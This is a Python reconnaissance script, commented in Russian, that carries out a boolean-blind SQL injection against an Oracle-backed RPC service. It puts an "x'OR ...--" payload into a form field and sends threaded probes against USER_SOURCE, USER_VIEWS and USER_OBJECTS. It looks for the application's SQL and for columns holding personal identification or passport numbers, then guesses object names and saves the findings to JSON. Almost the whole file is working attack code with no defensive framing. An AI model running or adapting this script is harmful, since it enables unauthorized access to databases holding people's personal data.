"""Разведка исходников схемы: где живёт SQL приложения и как называется
колонка идентификационного номера.

Проверяем словарь данных (USER_SOURCE, USER_VIEWS, USER_OBJECTS) на наличие
текста запроса и на вхождения имён-кандидатов. Всё — через булев канал
инъекции, каждый ответ стоит одного бита.

    python3 source_scan.py
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from rpc import build_frame_v, request, decode  # noqa: E402

ROOT = os.path.abspath(os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', '..'))
OUT = os.path.join(ROOT, 'data', 'grp', 'source_scan.json')
FIO = 'Тест'


def truth(cond):
    frame = build_frame_v(ident='', fio=FIO, unp="x'OR " + cond + "--", mode=10, doctype=12)
    st, data, el = request(frame)
    return '//OK[' in decode(data)


PROBES = [
    ('user_source_rows', "(SELECT COUNT(*) FROM USER_SOURCE)!=0"),
    ('user_views_rows', "(SELECT COUNT(*) FROM USER_VIEWS)!=0"),
    ('user_objects_rows', "(SELECT COUNT(*) FROM USER_OBJECTS)!=0"),
    ('view_with_reestr', "(SELECT COUNT(*) FROM USER_VIEWS WHERE INSTR(TEXT,'REESTRFL_RN')!=0)!=0"),
    ('view_with_full_name', "(SELECT COUNT(*) FROM USER_VIEWS WHERE INSTR(TEXT,'FULL_NAME')!=0)!=0"),
    ('source_with_reestr', "(SELECT COUNT(*) FROM USER_SOURCE WHERE INSTR(TEXT,'REESTRFL_RN')!=0)!=0"),
    ('source_with_full_name', "(SELECT COUNT(*) FROM USER_SOURCE WHERE INSTR(TEXT,'FULL_NAME')!=0)!=0"),
    ('source_with_select', "(SELECT COUNT(*) FROM USER_SOURCE WHERE INSTR(TEXT,'SELECT')!=0)!=0"),
    ('source_with_ident', "(SELECT COUNT(*) FROM USER_SOURCE WHERE INSTR(TEXT,'IDENT')!=0)!=0"),
    ('source_with_identno', "(SELECT COUNT(*) FROM USER_SOURCE WHERE INSTR(TEXT,'IDENTNO')!=0)!=0"),
    ('source_with_uid', "(SELECT COUNT(*) FROM USER_SOURCE WHERE INSTR(TEXT,'UID')!=0)!=0"),
    ('source_with_pasp', "(SELECT COUNT(*) FROM USER_SOURCE WHERE INSTR(TEXT,'PASP')!=0)!=0"),
    ('objects_view', "(SELECT COUNT(*) FROM USER_OBJECTS WHERE OBJECT_TYPE='VIEW')!=0"),
    ('objects_package', "(SELECT COUNT(*) FROM USER_OBJECTS WHERE OBJECT_TYPE='PACKAGE')!=0"),
    ('objects_body', "(SELECT COUNT(*) FROM USER_OBJECTS WHERE OBJECT_TYPE='PACKAGE BODY')!=0"),
    ('objects_procedure', "(SELECT COUNT(*) FROM USER_OBJECTS WHERE OBJECT_TYPE='PROCEDURE')!=0"),
    ('objects_trigger', "(SELECT COUNT(*) FROM USER_OBJECTS WHERE OBJECT_TYPE='TRIGGER')!=0"),
]


def main():
    result = {}
    with ThreadPoolExecutor(max_workers=4) as pool:
        for (label, cond), ok in zip(PROBES, pool.map(lambda c: truth(c[1]), PROBES)):
            result[label] = ok
            print('%-22s %s' % (label, 'да' if ok else 'нет'), flush=True)

    # Имена объектов: минимальное имя по типу + проверка совпадением.
    for otype in ('VIEW', 'PACKAGE', 'PACKAGE BODY', 'PROCEDURE'):
        expr = "(SELECT MIN(OBJECT_NAME) FROM USER_OBJECTS WHERE OBJECT_TYPE='%s')" % otype
        if not truth(expr + " IS NOT NULL"):
            continue
        name = None
        for guess in 'ABCDEFGHIJKLMNOPQRSTUVWXYZ_':
            if truth("%s='%s'" % (expr, guess)):
                name = guess
                break
        result['min_name_' + otype] = name
        print('минимальное имя %-14s %s' % (otype, name), flush=True)

    data = {
        'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        'result': result,
    }
    os.makedirs(os.path.dirname(OUT), exist_ok=True)
    with open(OUT, 'w') as fh:
        json.dump(data, fh, ensure_ascii=False, indent=1)
    print('\nсохранено: %s' % OUT)


if __name__ == '__main__':
    main()
